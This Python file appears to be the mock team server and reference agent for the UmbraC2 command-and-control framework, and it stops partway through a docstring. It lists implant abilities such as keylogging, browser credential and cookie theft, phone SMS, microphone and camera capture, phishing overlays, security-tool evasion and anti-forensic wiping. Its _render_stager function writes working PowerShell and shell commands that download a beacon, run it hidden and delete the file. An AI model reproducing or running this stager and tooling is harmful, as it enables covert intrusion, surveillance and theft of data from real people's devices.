#!/usr/bin/env python3
"""Development server + reference agent for UmbraC2.

This is a *test double*, not the team server: it implements enough of the
server side of umbra/v1 (handshake, check-in, task queue, operator RPC) to
exercise the operator console and the protocol without building Go.

It is also imported by the test-suite:

    python3 tools/mock_server.py --port 4002 --operator alice:<token>
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import ipaddress
import json
import os
import queue
import secrets
import socket
import ssl
import struct
import subprocess
import sys
import threading
import time
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import quote, urlencode, urlparse
import urllib.error
import urllib.request

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "operator"))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from umbra_cli import crypto, handshake, netio, peer, session, upk, wire, ws  # noqa: E402

import batch_transports  # noqa: E402
import module_runtime  # noqa: E402
import recon_runtime  # noqa: E402
import vpn_transport  # noqa: E402


# How long an agent stays online after its last check-in.  Mirrors
# store.OfflineGrace in the Go server.
OFFLINE_GRACE = 90

# The size of one upload task when an artifact is pushed to an agent.  A
# chunk travels inside a task batch, and the batch travels inside one frame,
# so the chunk stays well below the frame budget.
ARTIFACT_CHUNK = 256 * 1024

# The task kinds the reference agent can run.
#
# The agent advertises this list in its handshake, exactly like the Rust
# beacon does, so the server's capability check has something to work with:
# a task kind that is not in the list is refused the same way it would be
# refused against the real implant.
# The transports the framework knows.  The route of an agent names one of
# them; an unknown name is refused instead of being pushed to the beacon.
TRANSPORTS = ("tcp", "http", "dns", "ws", "smtp", "s3")

AGENT_CAPS = [
    "shell", "exec", "sysinfo", "recon", "pwd", "cwd", "ls", "tail", "hash",
    "download", "cat", "upload", "ps", "proc.kill", "sleep", "exit", "kill",
    "ping", "tunnel", "p2p", "bof", "ext", "inject", "creds", "token",
    "process.token", "privesc", "persist", "unpersist", "persist.list", "persist.verify",
    "persist.migrate", "persist.health", "update", "registry", "screenshot",
    "clipboard", "keylog", "keylog.file", "triage", "find", "netinfo",
    "session.open", "session.input", "session.close", "vpn", "scan",
    "resolve", "env", "touch", "evade.report", "evade.posture",
    "evade.profile", "evade.shape", "evade.killswitch", "hygiene.memory",
    "hygiene.process", "host.guide", "wmi.exec", "smb.exec", "winrm.exec", "dcom.exec",
    # The window of the phone: the accessibility service is what gives the
    # operator the screen and a hand on it.
    "ui.screen", "ui.tap", "ui.text", "ui.scroll", "ui.global", "ui.events",
    "ldap.query", "ssh.exec", "adcs.scan", "adcs.status",
    "ai.analyze", "ai.suggest", "evasion.amsi", "evasion.etw",
    # The senses of the phone: the location, the networks around it, the
    # people and the words of it.
    "gps.locate", "wifi.dump", "bluetooth.scan", "contacts.dump",
    "sms.dump", "call.logs", "emulator.detect",
    # The watchers: the things that happen without the operator asking.
    "sms.watch", "clipboard.sniff", "notifications.watch",
    # The ears and the eyes of the phone, and the screen it shows.
    "media.mic", "media.camera", "live.screen", "ui.stream",
    # The false screen, the databases and the end of the engagement.
    "phish.overlay", "app.dump", "anti.forensic", "evade.suicide",
    # The reconnaissance of the profiles, the map of the domain and the
    # suggestions that follow from the findings.
    "recon.suggest", "domain.map",
    # The loaders of the module ecosystem and the crypto the scripts and
    # the webassembly modules use.
    "wasm", "script", "shellcode", "crypto",
    # The senses of the desktop: the window table, the clipboard, the
    # screen in motion, the saved networks, the browsers, the security
    # software, the USB keys and the memory of a process.
    "window.list", "clipboard.watch", "screen.stream", "wifi.profiles",
    "browser.creds", "browser.cookies", "av.survey", "usb.history", "proc.memory",
    # The zero-footprint wipe: the surface of the implant, the removal of
    # the traces and the end of the engagement.
    "wipe.survey", "wipe.run", "wipe.verify", "wipe.self",
        "forensics.report", "forensics.timeline", "decommission", "wipe.deadman",
    # The hunt: the indicators of the team, looked for on the host.
    "hunt.scan",
    # The tripwires: the canaries of the team, planted and looked at.
    "canary.plant", "canary.check",
    # The baseline: the paths the team watches.
    "baseline.look",
]

# The module ABI.
#
# A module is a blob and a manifest.  The manifest opens with a magic and
# carries the version of the dialect it is written in, the argument schema,
# the output schema and the capabilities the module needs from the host.
# The server refuses to push a module to a host that lacks one of them, and
# the implant refuses to run a module whose manifest it cannot read.
MODULE_MAGIC = "UMBRAMOD1"
MODULE_ABI = 1


def _substitute_output(args: Dict[str, Any], output: bytes) -> Dict[str, Any]:
    """Replace the {{output}} placeholder in the arguments of a stage."""
    text = output.decode("utf-8", "replace")[:65536]

    def walk(value: Any) -> Any:
        if isinstance(value, str):
            return value.replace("{{output}}", text)
        if isinstance(value, dict):
            return {k: walk(v) for k, v in value.items()}
        if isinstance(value, list):
            return [walk(v) for v in value]
        return value

    return {k: walk(v) for k, v in args.items()}


def _stamp(ts: float) -> str:
    """A unix time as the UTC stamp the protocol writes."""
    return time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(float(ts)))


def _now() -> int:
    return int(time.time())


def _otp_code(secret: str, when: Optional[float] = None) -> str:
    """The code of the moment, as RFC 6238 says it is.

    The arithmetic is the standard one -- HMAC-SHA1 over the counter of
    the step, the byte that says where the number starts, the number
    itself -- so the code of the test double is the code of the phone
    of the operator and the code of the Go server.
    """
    cleaned = secret.strip().upper().replace(" ", "").replace("-", "")
    if not cleaned:
        raise ValueError("the secret is empty")
    padding = "=" * ((8 - len(cleaned) % 8) % 8)
    key = base64.b32decode(cleaned + padding, casefold=True)
    if len(key) < 10:
        raise ValueError("the secret is too short")
    counter = int((when if when is not None else time.time()) // 30)
    digest = hmac.new(key, struct.pack(">Q", counter), hashlib.sha1).digest()
    offset = digest[-1] & 0x0F
    value = struct.unpack(">I", digest[offset:offset + 4])[0] & 0x7FFFFFFF
    return f"{value % 1000000:06d}"


def _otp_match_step(secret: str, code: str,
                    when: Optional[float] = None) -> Optional[int]:
    """The step a code answers to, or None when it answers to none.

    The window is one step on each side: a phone whose clock is a
    little off still works, and a code from an hour ago does not.
    """
    code = str(code or "").strip()
    if len(code) != 6 or not code.isdigit():
        return None
    moment = time.time() if when is None else when
    for delta in (-1, 0, 1):
        try:
            want = _otp_code(secret, moment + delta * 30)
        except ValueError:
            return None
        if hmac.compare_digest(want, code):
            return int((moment + delta * 30) // 30)
    return None


def _otp_verify(secret: str, code: str, when: Optional[float] = None) -> bool:
    """Say whether the code is the code of the moment."""
    return _otp_match_step(secret, code, when) is not None


def _parse_not_before(value: Any) -> int:
    """Read a not_before: the earliest moment a task may be delivered.

    Same spellings as the deadline (a unix timestamp or an RFC 3339
    time); zero means the task may go now.
    """
    try:
        return _parse_deadline(value)
    except ValueError as exc:
        raise ValueError(str(exc).replace("deadline", "not_before")) from exc


def _parse_deadline(value: Any) -> int:
    """Read the deadline of a task: a unix timestamp or an RFC 3339 time.

    An empty value means no deadline at all: the task is worth running
    whenever the host comes back.
    """
    if value is None:
        return 0
    if isinstance(value, bool):
        raise ValueError("the deadline must be a unix timestamp or an RFC 3339 time")
    if isinstance(value, (int, float)):
        return int(value)
    text = str(value).strip()
    if not text:
        return 0
    try:
        return int(text)
    except ValueError:
        pass
    try:
        import datetime

        stamp = datetime.datetime.fromisoformat(text.replace("Z", "+00:00"))
        if stamp.tzinfo is None:
            stamp = stamp.replace(tzinfo=datetime.timezone.utc)
        return int(stamp.timestamp())
    except ValueError:
        raise ValueError("the deadline %r is neither a unix timestamp nor an "
                         "RFC 3339 time" % text)


def _parse_timeout(value: Any) -> int:
    """Read the timeout of a task: a number of seconds or a duration.

    A timeout that is not positive means that the server's own timeout
    applies, exactly as it did before the operator could ask for one.
    """
    if value is None:
        return 0
    if isinstance(value, bool):
        raise ValueError("the timeout must be a number of seconds")
    if isinstance(value, (int, float)):
        return int(value)
    text = str(value).strip()
    if not text:
        return 0
    try:
        return int(text)
    except ValueError:
        pass
    units = {"s": 1, "m": 60, "h": 3600, "d": 86400}
    if len(text) > 1 and text[-1] in units:
        try:
            return int(float(text[:-1]) * units[text[-1]])
        except ValueError:
            pass
    raise ValueError("the timeout %r is neither a number of seconds nor a "
                     "duration" % text)


def _expand_scan_target(target: str, cap: int) -> List[str]:
    """Expand a scan target into the addresses the scan walks.

    The target is one IPv4 address or a CIDR block.  The expansion is done
    by hand and the number of addresses is capped, so a /8 cannot turn into
    sixteen million connect attempts.
    """
    try:
        if "/" in target:
            base, _, bits = target.partition("/")
            network = ipaddress.ip_network(f"{base}/{bits}", strict=False)
        else:
            network = ipaddress.ip_network(f"{target}/32", strict=False)
    except ValueError:
        return []
    start = int(network.network_address)
    end = int(network.broadcast_address)
    out: List[str] = []
    for value in range(start, end + 1):
        out.append(str(ipaddress.ip_address(value)))
        if len(out) >= cap:
            break
    return out


def _parse_scan_ports(spec: str) -> List[int]:
    """Parse a port list: "80", "80,443" or "8000-8100"."""
    out: List[int] = []
    for part in spec.split(","):
        part = part.strip()
        if not part:
            continue
        if "-" in part:
            low, _, high = part.partition("-")
            try:
                first, last = int(low), int(high)
            except ValueError:
                continue
            if last < first or last > 65535:
                continue
            out.extend(range(first, last + 1))
        else:
            try:
                port = int(part)
            except ValueError:
                continue
            if port > 65535:
                continue
            out.append(port)
    return out[:256]


def decode_psk(raw: str) -> bytes:
    """The agent key the operator wrote, as the bytes the protocol uses.

    The operator writes the key as hex -- the server prints it that way and
    the beacons read it that way -- so the hex is decoded here.  A value
    that is not hex is taken as it is, which is what a lab that puts raw
    bytes in the environment needs.  The two sides have to agree on this,
    or the server and the beacons do not share a key at all.
    """
    text = raw.strip()
    if not text:
        return b""
    if len(text) % 2 == 0 and all(c in "0123456789abcdefABCDEF" for c in text):
        decoded = bytes.fromhex(text)
        if len(decoded) >= 16:
            return decoded
    return text.encode()


def decode_psk_bytes(raw: bytes) -> bytes:
    """The same rule, for a key that is already bytes."""
    try:
        text = raw.decode("ascii")
    except (UnicodeDecodeError, AttributeError):
        return raw
    if not text or not text.isprintable():
        return raw
    return decode_psk(text)


def new_id(prefix: str) -> str:
    return f"{prefix}-{crypto.random_bytes(4).hex()}"


# ---------------------------------------------------------------------------
# the module ABI
#
# The manifest of a module is what the server verifies, what the operator
# reads and what the implant checks before it runs anything.  The helpers
# below build it in the three shapes it travels in: the catalogue view the
# operator sees, the search index and the wire form that goes into the task.
# ---------------------------------------------------------------------------
def _module_view(entry: Dict[str, Any]) -> Dict[str, Any]:
    """The catalogue view of a module."""
    schema = list(entry.get("args") or [])
    return {
        "name": entry["name"],
        "version": entry.get("version", ""),
        "os": entry.get("os", "windows"),
        "arch": entry.get("arch", "amd64"),
        "format": entry.get("format", "coff"),
        "sha256": entry.get("sha256", ""),
        "size": entry.get("size", 0),
        "description": entry.get("description", ""),
        "magic": entry.get("magic", MODULE_MAGIC),
        "abi": int(entry.get("abi", MODULE_ABI)),
        "caps": list(entry.get("caps") or []),
        "requires": list(entry.get("requires") or []),
        "args": [a.get("name", "") for a in schema],
        "schema": schema,
        "output": dict(entry.get("output") or {}),
    }


def _module_matches(entry: Dict[str, Any], needle: str) -> bool:
    """Whether a module matches a lower case search query."""
    fields = [
        entry.get("name", ""),
        entry.get("description", ""),
        entry.get("os", ""),
        entry.get("arch", ""),
        entry.get("format", ""),
        entry.get("version", ""),
    ]
    fields.extend(entry.get("caps") or [])
    fields.extend(entry.get("requires") or [])
    for field in fields:
        if needle in str(field).lower():
            return True
    for arg in entry.get("args") or []:
        if needle in f"{arg.get('name', '')} {arg.get('help', '')}".lower():
            return True
    return False


def _module_manifest(entry: Dict[str, Any]) -> Dict[str, Any]:
    """The manifest that travels with the module inside the task.

    The implant reads this one: it refuses a module whose manifest it cannot
    read, it refuses a module that needs a capability it does not have and it
    refuses arguments that do not fit the schema.
    """
    schema = list(entry.get("args") or [])
    args = []
    for arg in schema:
        item = {
            "name": arg.get("name", ""),
            "type": arg.get("type", "string"),
            "required": bool(arg.get("required")),
        }
        if arg.get("default"):
            item["default"] = arg["default"]
        if arg.get("help"):
            item["help"] = arg["help"]
        args.append(item)
    manifest = {
        "magic": entry.get("magic", MODULE_MAGIC),
        "abi": int(entry.get("abi", MODULE_ABI)),
        "name": entry["name"],
        "version": entry.get("version", ""),
        "description": entry.get("description", ""),
        "os": entry.get("os", "windows"),
        "arch": entry.get("arch", "amd64"),
        "format": entry.get("format", "coff"),
        "digest": "sha256:" + entry.get("sha256", ""),
        "caps": list(entry.get("caps") or []),
        "args": args,
        "output": dict(entry.get("output") or {}),
    }
    return manifest


def _argument_fits(kind: str, value: Any) -> bool:
    """Whether a value fits the declared type of an argument."""
    if kind == "string":
        return isinstance(value, str)
    if kind == "int":
        return isinstance(value, int) and not isinstance(value, bool)
    if kind == "bool":
        return isinstance(value, bool)
    if kind == "bytes":
        return isinstance(value, (bytes, bytearray))
    # An unknown kind is a module that says nothing about its argument: the
    # value is passed through unchanged.
    return True


def _module_arguments(manifest: Dict[str, Any], args: Dict[str, Any]) -> Dict[str, Any]:
    """Check the arguments of a module against its schema.

    A required argument that is missing stops the module, and a value of the
    wrong kind stops it too: a module that asks for a number and gets a word
    would fail in a way the operator cannot see.
    """
    out: Dict[str, Any] = {}
    for arg in manifest.get("args") or []:
        name = str(arg.get("name", ""))
        if not name:
            continue
        kind = str(arg.get("type", "string") or "string")
        if name in args:
            value = args[name]
            if not _argument_fits(kind, value):
                raise ValueError(
                    f"the argument {name} of the module is a {kind}")
            out[name] = value
            continue
        default = arg.get("default")
        if default not in (None, ""):
            out[name] = default
            continue
        if arg.get("required"):
            raise ValueError(f"the module needs the argument {name}")
    for name, value in args.items():
        out.setdefault(name, value)
    return out


def _render_stager(platform: str, transport: str, server: str, url: str,
                   digest: str, agent_id: str, mode: str, store_name: str,
                   store_base: str, args: Dict[str, Any]) -> Optional[str]:
    """Render a stager, the way the Go server renders it.

    The test double mirrors the shapes of the real stager: the download
    stager, the stager that pulls the beacon from the file store of the
    server, the offline stager that carries the beacon inside itself, and
    the shim that only proves the digest.  The environment it exports is
    the one the implant expects for that transport.
    """
    if platform not in ("windows", "linux", "macos"):
        return None
    if transport not in ("tcp", "http", "ws", "dns", "smtp", "s3"):
        return None
    if mode not in ("download", "store", "offline", "shim"):
        return None
    env = [
        f"UMBRA_SERVER={server}",
        f"UMBRA_TRANSPORT={transport}",
        f"UMBRA_SLEEP=5",
        f"UMBRA_JITTER=20",
    ]
    if agent_id:
        env.append(f"UMBRA_AGENT_ID={agent_id}")
    if transport == "http":
        env.append(f"UMBRA_HTTP_PATH={args.get('http_path', '/api/v1/beacon')}")
        if args.get("http_profile"):
            env.append(f"UMBRA_HTTP_PROFILE={args['http_profile']}")
        if args.get("http_host_header"):
            env.append(f"UMBRA_HTTP_HOST_HEADER={args['http_host_header']}")
    if transport == "ws":
        env.append(f"UMBRA_WS_PATH={args.get('ws_path', '/api/v1/beacon')}")
    if transport == "dns":
        if args.get("dns_resolver"):
            env.append(f"UMBRA_DNS_RESOLVER={args['dns_resolver']}")
        if args.get("dns_domain"):
            env.append(f"UMBRA_DNS_DOMAIN={args['dns_domain']}")
    if transport == "smtp":
        if args.get("smtp_addr"):
            env.append(f"UMBRA_SMTP_ADDR={args['smtp_addr']}")
        if args.get("pop3_addr"):
            env.append(f"UMBRA_POP3_ADDR={args['pop3_addr']}")
    if transport == "s3":
        if args.get("s3_endpoint"):
            env.append(f"UMBRA_S3_ENDPOINT={args['s3_endpoint']}")
        if args.get("s3_region"):
            env.append(f"UMBRA_S3_REGION={args['s3_region']}")

    payload_url = url
    if mode == "store":
        if not store_name or not store_base:
            return None
        base = store_base.rstrip("/")
        if not base.startswith(("http://", "https://")):
            base = "http://" + base
        payload_url = f"{base}/api/v1/artifact/{store_name}"
    if mode == "shim":
        if not digest or not url:
            return None
    if mode in ("download", "shim") and not payload_url:
        return None

    windows = platform == "windows"
    if mode == "offline":
        blob = args.get("payload")
        if isinstance(blob, str):
            blob = blob.encode()
        if not blob:
            return None
        encoded = base64.b64encode(bytes(blob)).decode()
        if windows:
            script = ("$ErrorActionPreference='Stop';"
                      f"$b='{encoded}';"
                      "$t=[IO.Path]::GetTempFileName();"
                      "[IO.File]::WriteAllBytes($t,[Convert]::FromBase64String($b));")
        else:
            script = ("set -e;"
                      f"b='{encoded}';"
                      "t=$(mktemp);"
                      "printf '%s' \"$b\" | base64 -d > \"$t\";")
    elif windows:
        script = ("$ErrorActionPreference='Stop';"
                  f"$u='{payload_url}';"
                  "$t=[IO.Path]::GetTempFileName();"
                  "Invoke-WebRequest -Uri $u -OutFile $t;")
    else:
        script = ("set -e;"
                  f"u='{payload_url}';"
                  "t=$(mktemp);"
                  "curl -fsSL \"$u\" -o \"$t\";")
    if digest:
        if windows:
            script += (f"$h='{digest.lower()}';"
                       "if((Get-FileHash -Algorithm SHA256 $t).Hash.ToLower() "
                       "-ne $h){Remove-Item $t;throw 'umbra: digest mismatch'};")
        else:
            script += (f"echo '{digest.lower()}  \"$t\"' "
                       "| sha256sum -c - >/dev/null;")
    if mode == "shim":
        # The shim only proves the digest and hands the path over.
        script += "Write-Output $t;" if windows else "printf '%s' \"$t\";"
        return script
    if windows:
        for item in env:
            script += f"$env:{item};"
        script += ("Start-Process -FilePath $t -ArgumentList '-server',"
                   "'$env:UMBRA_SERVER' -WindowStyle Hidden;")
        script += "Remove-Item $t -ErrorAction SilentlyContinue;"
    else:
        script += "chmod +x \"$t\";"
        for item in env:
            script += f"export {item};"
        script += "\"$t\" >/dev/null 2>&1 &"
        script += "rm -f \"$t\";"
    return script


def _module_key(values: Dict[str, Any]) -> bytes:
    """The key a module decrypts with, read from its arguments."""
    raw = values.get("key")
    if not isinstance(raw, str):
        return b""
    try:
        return bytes.fromhex(raw.strip())
    except ValueError:
        return b""


def _run_wasm(data: bytes, values: Dict[str, Any], caps: List[str],
              name: str) -> Tuple[int, bytes, str, Dict[str, Any]]:
    """Run a webassembly module in memory.

    The interpreter is the twin of the one in the implant: the same subset,
    the same host API and the same refusals.
    """
    try:
        code, out = module_runtime.run_wasm(data, list(caps), _module_key(values))
    except module_runtime.ModuleError as exc:
        return 1, b"", str(exc), {}
    return 0, out, "", {
        "module": name,
        "format": "wasm",
        "code": code,
    }


def _run_script(data: bytes, values: Dict[str, Any], caps: List[str],
                name: str) -> Tuple[int, bytes, str, Dict[str, Any]]:
    """Run a script module in memory.

    The dialect is the twin of the one in the implant: the same grammar,
    the same host API and the same refusals.
    """
    source = data.decode("utf-8", "replace")
    arguments = {str(key): str(value) for key, value in values.items()}
    try:
        code, out = module_runtime.run_script(source, list(caps), arguments)
    except module_runtime._ScriptError as exc:
        return 1, b"", str(exc), {}
    return 0, out, "", {
        "module": name,
        "format": "script",
        "code": code,
    }


# ---------------------------------------------------------------------------
# pivoting
#
# The test double implements the same callback protocol as the Go server:
# the agent dials back, announces the session id in the HELLO metadata and
# then serves logical streams.
# ---------------------------------------------------------------------------
def socks5_connect(conn: socket.socket, user: str = "", password: str = "") -> Tuple[Optional[str], int]:
    """Read a SOCKS5 CONNECT request.

    Returns ``(host, port)`` or ``(None, 0)`` when the client did not ask
    for a plain TCP connection.  Only the CONNECT command is supported,
    exactly like the Go implementation; the username and password method
    (RFC 1929) is used when the operator configured credentials.
    """
    try:
        head = conn.recv(2)
        if len(head) < 2:
            return None, 0
        conn.recv(head[1])  # the offered authentication methods
        if user:
            # The proxy asks for a user and a password.
            conn.sendall(b"\x05\x02")
            version = conn.recv(1)
            if not version or version[0] != 0x01:
                return None, 0
            name_len = conn.recv(1)
            if not name_len:
                return None, 0
            name = conn.recv(name_len[0])
            pass_len = conn.recv(1)
            if not pass_len:
                return None, 0
            secret = conn.recv(pass_len[0])
            if name.decode("utf-8", "replace") != user or secret.decode("utf-8", "replace") != password:
                conn.sendall(b"\x01\x01")
                return None, 0
            conn.sendall(b"\x01\x00")
        else:
            conn.sendall(b"\x05\x00")  # "no authentication required"
        request = conn.recv(4)
        if len(request) < 4 or request[1] != 0x01:
            conn.sendall(b"\x05\x07\x00\x01" + b"\x00" * 6)
            return None, 0
        atyp = request[3]
        if atyp == 0x01:
            host = socket.inet_ntoa(conn.recv(4))
        elif atyp == 0x04:
            # An IPv6 address: sixteen bytes, the way the protocol says.
            host = socket.inet_ntop(socket.AF_INET6, conn.recv(16))
        elif atyp == 0x03:
            length = conn.recv(1)
            if not length:
                return None, 0
            host = conn.recv(length[0]).decode("ascii", "replace")
        else:
            conn.sendall(b"\x05\x08\x00\x01" + b"\x00" * 6)
            return None, 0
        raw_port = conn.recv(2)
        if len(raw_port) < 2:
            return None, 0
        # The success answer is not sent here: the caller sends it when
        # the target is really reachable, and refuses it when the target
        # is on the deny list.
        return host, int.from_bytes(raw_port, "big")
    except OSError:
        return None, 0


def _peer_name(conn: Optional[socket.socket]) -> str:
    """The name of the client of a connection.

    A socket of the file system has a path, not an address and a port.
    """
    if conn is None:
        return ""
    try:
        name = conn.getpeername()
    except OSError:
        return ""
    if isinstance(name, tuple):
        return str(name[0]) if name else ""
    return str(name)


def _local_name(conn: Optional[socket.socket]) -> str:
    """The name of the local end of a connection."""
    if conn is None:
        return ""
    try:
        name = conn.getsockname()
    except OSError:
        return ""
    if isinstance(name, tuple):
        return str(name[0]) if name else ""
    return str(name)


def _socks5_reply(rep: int, bind_host: str) -> bytes:
    """The SOCKS5 answer: the code and the address of the listener.

    The family of the listener is kept: a proxy that listens on the IPv6
    loopback answers with an IPv6 address, so a client on an IPv6-only
    network is not told about an address it cannot use.
    """
    try:
        socket.inet_pton(socket.AF_INET6, bind_host)
        return bytes([0x05, rep, 0x00, 0x04]) + socket.inet_pton(socket.AF_INET6, bind_host) + b"\x00\x00"
    except OSError:
        pass
    return bytes([0x05, rep, 0x00, 0x01]) + b"\x00" * 4 + b"\x00\x00"


def _is_ip(host: str) -> bool:
    """Whether a target is an address and not a name."""
    try:
        socket.inet_aton(host)
        return True
    except OSError:
        pass
    try:
        socket.inet_pton(socket.AF_INET6, host)
        return True
    except OSError:
        return False


def _denied(rules: List[str], host: str, port: int) -> bool:
    """Whether the proxy refuses a target.

    A rule is "host" or "host:port"; a rule without a port refuses every
    port of the host.
    """
    if not host:
        return False
    name = host.lower()
    for rule in rules:
        rule = str(rule).strip().lower()
        if not rule:
            continue
        want, _, want_port = rule.partition(":")
        if want_port:
            try:
                if int(want_port) != port:
                    continue
            except ValueError:
                pass
        if want == name:
            return True
    return False


class TunnelStream:
    """One logical stream inside a tunnel session."""

    def __init__(self, stream_id: str) -> None:
        self.id = stream_id
        # The answer to the open request: None means "connected".
        self.result: "queue.Queue[Optional[str]]" = queue.Queue(maxsize=1)
        self.data: "queue.Queue[bytes]" = queue.Queue(maxsize=64)
        self.closed = threading.Event()
        # The session this stream belongs to: it is what carries the
        # bytes.  A stream of a peer link carries them on the peer
        # session instead.
        self.session: Any = None
        # The bytes that were read but not asked for: a read must return
        # exactly what the caller wanted, and a chunk can be larger.
        self._buf = bytearray()
        self._buf_lock = threading.Lock()

    # -- the bytes -------------------------------------------------------
    def write(self, data: bytes) -> int:
        """Send bytes over this stream."""
        if not data:
            return 0
        self.session.send(wire.MsgType.TUNNEL_DATA, {"stream": self.id, "data": data})
        return len(data)

    def read(self, count: int) -> bytes:
        """Read exactly ``count`` bytes; an empty result means the end."""
        with self._buf_lock:
            while len(self._buf) < count:
                try:
                    chunk = self.data.get(timeout=0.2)
                except queue.Empty:
                    if self.closed.is_set():
                        return b""
                    continue
                if not chunk:
                    return b""
                self._buf += chunk
            out = bytes(self._buf[:count])
            del self._buf[:count]
            return out


class TunnelSession:
    """One agent callback connection.

    The server drives the session: it asks the agent to open a connection to
    a target and relays the bytes over the callback.
    """

    def __init__(
        self,
        server: "MockServer",
        agent_id: str,
        sid: str,
        stream: netio.Stream,
        sess: session.Session,
    ) -> None:
        self.server = server
        self.agent_id = agent_id
        self.sid = sid
        self.stream = stream
        self.sess = sess
        # "callback" is the session the server opened to this agent;
        # "peer" is the link another beacon (or the server) dialled in.
        self.kind = "callback"
        self.gate = netio.SendGate(sess, stream)
        self.streams: Dict[str, TunnelStream] = {}
        self.lock = threading.Lock()
        self.ready = threading.Event()
        self.done = threading.Event()

    def send(self, msg_type: int, body: Dict[str, Any]) -> None:
        self.gate.send(msg_type, body)

    def read_loop(self) -> None:
        try:
            while not self.server._stop.is_set():
                msg_type, body = self.sess.decrypt_message(self.stream.recv_frame())
                if msg_type == wire.MsgType.TUNNEL_OPEN:
                    self._on_open(body)
                elif msg_type == wire.MsgType.TUNNEL_DATA:
                    self._on_data(body)
                elif msg_type == wire.MsgType.TUNNEL_CLOSE:
                    self._on_close(body)
        except Exception:
            pass
        finally:
            self.close()

    def _on_open(self, body: Dict[str, Any]) -> None:
        op = str(body.get("op", ""))
        sid = str(body.get("stream", ""))
        if op == "ready":
            self.ready.set()
            return
        if op != "result":
            return
        with self.lock:
            st = self.streams.get(sid)
        if st is None:
            return
        ok = bool(body.get("ok"))
        err = str(body.get("err", ""))
        st.result.put(None if ok else (err or "the agent refused the stream"))

    def _on_data(self, body: Dict[str, Any]) -> None:
        sid = str(body.get("stream", ""))
        data = body.get("data") or b""
        with self.lock:
            st = self.streams.get(sid)
        if st is None:
            return
        try:
            st.data.put_nowait(bytes(data))
        except queue.Full:
            st.closed.set()

    def _on_close(self, body: Dict[str, Any]) -> None:
        sid = str(body.get("stream", ""))
        with self.lock:
            st = self.streams.get(sid)
        if st is not None:
            st.closed.set()

    def open_stream(self, host: str, port: int, timeout: float = 20.0) -> TunnelStream:
        """Ask the agent to connect to ``host:port`` and wait for the answer."""
        sid = new_id("s")
        st = TunnelStream(sid)
        st.session = self
        with self.lock:
            self.streams[sid] = st
        self.send(
            wire.MsgType.TUNNEL_OPEN,
            {"stream": sid, "op": "open", "host": host, "port": int(port)},
        )
        try:
            err = st.result.get(timeout=timeout)
        except queue.Empty:
            err = "the agent did not answer the stream request"
        if err:
            with self.lock:
                self.streams.pop(sid, None)
            raise RuntimeError(err)
        return st

    def close(self) -> None:
        if self.done.is_set():
            return
        self.done.set()
        with self.lock:
            streams = list(self.streams.values())
            self.streams.clear()
        for st in streams:
            st.closed.set()
        with self.server._lock:
            if self.server.tunnel_sessions.get(self.agent_id) is self:
                del self.server.tunnel_sessions[self.agent_id]
        if self.kind == "peer":
            self.server.emit("pivot.peer_closed", self.agent_id,
                             data={"session": self.sid})
        else:
            self.server.emit("pivot.session_closed", self.agent_id,
                             data={"session": self.sid})


# ---------------------------------------------------------------------------
# server
# ---------------------------------------------------------------------------
def _peek_first(conn: socket.socket, count: int) -> Tuple[bytes, bytes]:
    """Look at the first bytes of a connection.

    A plain socket peeks at itself and gives nothing away.  A TLS socket
    cannot: OpenSSL refuses the peek flag, so the bytes are read and
    handed back to the caller, which puts them in front of the stream.
    """
    if not isinstance(conn, ssl.SSLSocket):
        try:
            return conn.recv(count, socket.MSG_PEEK), b""
        except OSError:
            return b"", b""
    buf = bytearray()
    try:
        while len(buf) < count:
            chunk = conn.recv(count - len(buf))
            if not chunk:
                break
            buf += chunk
    except OSError:
        return b"", b""
    # The bytes were taken off the socket, so they are handed back: the
    # caller puts them in front of whatever reads the connection next.
    return bytes(buf), bytes(buf)


# The stage of an intrusion a task kind belongs to.  Kept beside the mock
# so a test of the console does not need the Go server to say what stage a
# kind is; the Go table is the one that ships, and the two are compared by
# tests/test_protocol.py rather than trusted to stay in step by memory.
DWELL_STAGES: Dict[str, str] = {
    "shell": "access", "sysinfo": "access", "recon": "access",
    "bof": "execute", "script": "execute",
    "ls": "collect", "cat": "collect", "download": "collect", "creds": "collect",
    "tunnel": "move", "p2p": "move", "ldap.query": "move",
    "persist": "persist", "install": "persist",
    "wipe.run": "impact", "proc.kill": "impact", "upload": "impact",
}

DWELL_SENSORS: Dict[str, List[str]] = {
    "access": ["process_creation", "network_connection", "file_creation", "dns_query"],
    "execute": ["process_creation", "image_load", "script_block"],
    "collect": ["file_access", "process_access", "clipboard_access", "keystroke",
                "screen_capture", "registry_access", "credential_access"],
    "move": ["network_connection", "named_pipe", "remote_thread", "ldap_query",
             "authentication"],
    "persist": ["file_creation", "registry_set_value", "service_install",
                "scheduled_task", "boot_record"],
    "impact": ["file_delete", "process_terminate", "event_log_clear", "volume_access"],
}

DWELL_ORDER = ["access", "execute", "collect", "move", "persist", "impact", "unknown"]


def _dwell_stage(kind: str) -> str:
    return DWELL_STAGES.get(kind, "unknown")


def _human_dwell(dwell_ms: int) -> str:
    """A duration a person can read.  A day or more keeps two digits on the
    hours, so `6d05h` does not read as `6d5h`."""
    seconds = int(dwell_ms) // 1000
    if seconds < 60:
        return f"{seconds}s"
    minutes, seconds = divmod(seconds, 60)
    if minutes < 60:
        return f"{minutes}m{seconds:02d}s"
    hours, minutes = divmod(minutes, 60)
    if hours < 24:
        return f"{hours}h{minutes:02d}m"
    days, hours = divmod(hours, 24)
    return f"{days}d{hours:02d}h"


def _no_path_note(goal: str, hosts: int, creds: int) -> str:
    if hosts == 0:
        return "no host is owned yet: there is nowhere for a path to start"
    if creds == 0:
        return (f"no material is in the vault: {goal} is not reachable because "
                "nothing was collected, not because nothing exists")
    return (f"{goal} is not reachable from the hosts this engagement holds in at "
            "most four hops: the material does not join up")


def _path_summary(paths, hosts: int, creds: int) -> str:
    if not paths:
        return _no_path_note("the fleet", hosts, creds)
    accounts = {account for path in paths for account in path["accounts"]}
    nearest = paths[0]
    return (f"{len(paths)} host(s) reachable from the {hosts} this engagement holds: "
            f"the nearest is {nearest['to']} in {nearest['length']} hop(s), and "
            f"walking every path would spend {len(accounts)} account(s) that then "
            "need rotating.  These are plans and not promises.")


def _path_host(name: str) -> str:
    return str(name or "").strip().lower().rstrip(".")


def _killpath(owned, creds, goal: str = "", max_hops: int = 4) -> Dict[str, Any]:
    """The fewest hops from an owned host to `goal`, over the vault.

    A credential is an edge in two directions: material found on a host
